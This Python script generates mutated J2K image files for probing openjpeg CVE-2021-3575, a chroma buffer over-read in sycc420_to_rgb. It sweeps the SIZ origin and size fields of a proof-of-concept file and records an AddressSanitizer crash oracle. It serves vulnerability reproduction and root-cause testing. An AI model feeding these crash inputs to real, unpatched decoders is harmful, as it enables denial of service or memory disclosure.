#!/usr/bin/env python3
"""Generate J2K probe files for openjpeg.cve-2021-3575 by mutating the SIZ
marker of the dataset PoC (poc.j2k), sweeping the image origin (XOsiz,YOsiz)
and reference-grid size (Xsiz,Ysiz) that drive sycc420_to_rgb.

The reported crash is a one-element over-read of the chroma (cb/cr) buffer in
the last-row branch of sycc420_to_rgb (the `if (i < loopmaxh)` block) when the
image origin x0 is odd.  The decoder derives, for the single tile that covers
the whole image, the luma width/height maxw = Xsiz-XOsiz, maxh = Ysiz-YOsiz
(component 0 has dx=dy=1) and the colour converter sets
  offx = x0 & 1,  loopmaxw = maxw - offx
  offy = y0 & 1,  loopmaxh = maxh - offy
The last-row branch is reached when loopmaxh is odd.  The chroma plane has
width cbw = ceildiv(Xsiz,2) - ceildiv(XOsiz,2) (components 1 and 2 have
dx=dy=2).  The base last-row branch reads ceildiv(maxw,2) chroma samples for
that final row (it uses the luma width maxw and omits the offx skip), while the
row holds only cbw samples, so it over-reads exactly when ceildiv(maxw,2) > cbw.
When offx == 0 (XOsiz even) this is never true; when offx == 1 it holds for the
maxw parities that make ceildiv(maxw,2) exceed cbw.  The oracle is therefore:
  expected = ASAN  if (loopmaxh is odd and ceildiv(maxw,2) > cbw)
             OK    otherwise
This oracle (a count of chroma samples the base reads against the plane width)
reproduces every result of the base run in logs/openjpeg.cve-2021-3575 (an
earlier run with the coarser offx-only oracle served as the exploratory probe
that revealed the maxw-parity dependence; see the note).  Only the SIZ geometry
fields are changed; the component definitions (3 comps, comp0 dx=dy=1,
comp1/comp2 dx=dy=2) are kept so color_sycc_to_rgb always dispatches to
sycc420_to_rgb.  Whether a mutated file still reaches the colour converter is
confirmed from the instrumented build's SYCC420-ENTER line, not assumed here.

Usage: python3 sycc420_cases.py POC_J2K OUTDIR
Writes OUTDIR/<name>.j2k and OUTDIR/index.tsv
(columns: name XOsiz YOsiz Xsiz Ysiz offx offy maxw maxh loopmaxh lastrow expected).
"""
import struct
import sys
from pathlib import Path

# SIZ field byte offsets, relative to the start of the file, as parsed from the
# dataset PoC: marker FF51 at 2, then Lsiz(2) Rsiz(2) then the 8 grid uint32s.
OFF_X = 8    # Xsiz
OFF_Y = 12   # Ysiz
OFF_XO = 16  # XOsiz
OFF_YO = 20  # YOsiz


def ceildiv(a, b):
    return (a + b - 1) // b


def geometry(XOsiz, YOsiz, Xsiz, Ysiz):
    maxw = Xsiz - XOsiz
    maxh = Ysiz - YOsiz
    offx = XOsiz & 1
    offy = YOsiz & 1
    loopmaxh = maxh - offy
    lastrow = (loopmaxh % 2) == 1
    cbw = ceildiv(Xsiz, 2) - ceildiv(XOsiz, 2)
    expected = "ASAN" if (lastrow and ceildiv(maxw, 2) > cbw) else "OK"
    return offx, offy, maxw, maxh, loopmaxh, lastrow, expected


def cases():
    # (name, XOsiz, YOsiz, Xsiz, Ysiz)
    out = []
    # The dataset PoC geometry.
    out.append(("poc_geom", 7, 7, 32, 19))
    # 2x2x4 grid over x0 parity, y0 parity and Ysiz (last-row parity), Xsiz=32.
    for xo in (7, 8):          # offx 1 / 0
        for yo in (7, 8):      # offy 1 / 0
            for ys in (18, 19, 20, 21):
                name = f"g_xo{xo}_yo{yo}_ys{ys}"
                out.append((name, xo, yo, 32, ys))
    # Width neighbours at the crashing origin (XOsiz=7, YOsiz=7, Ysiz=19).
    for xs in (30, 31, 33, 34):
        out.append((f"w_xs{xs}", 7, 7, xs, 19))
    return out


def main():
    poc, outdir = Path(sys.argv[1]), Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    base = bytearray(poc.read_bytes())
    rows = ["\t".join(["name", "XOsiz", "YOsiz", "Xsiz", "Ysiz", "offx", "offy",
                       "maxw", "maxh", "loopmaxh", "lastrow", "expected"])]
    seen = set()
    for name, xo, yo, xs, ys in cases():
        if name in seen:
            continue
        seen.add(name)
        b = bytearray(base)
        struct.pack_into(">I", b, OFF_X, xs)
        struct.pack_into(">I", b, OFF_Y, ys)
        struct.pack_into(">I", b, OFF_XO, xo)
        struct.pack_into(">I", b, OFF_YO, yo)
        (outdir / f"{name}.j2k").write_bytes(b)
        offx, offy, maxw, maxh, loopmaxh, lastrow, expected = geometry(xo, yo, xs, ys)
        rows.append("\t".join(str(x) for x in
                    [name, xo, yo, xs, ys, offx, offy, maxw, maxh, loopmaxh,
                     int(lastrow), expected]))
    (outdir / "index.tsv").write_text("\n".join(rows) + "\n")
    print(f"wrote {len(seen)} cases to {outdir}")


if __name__ == "__main__":
    main()
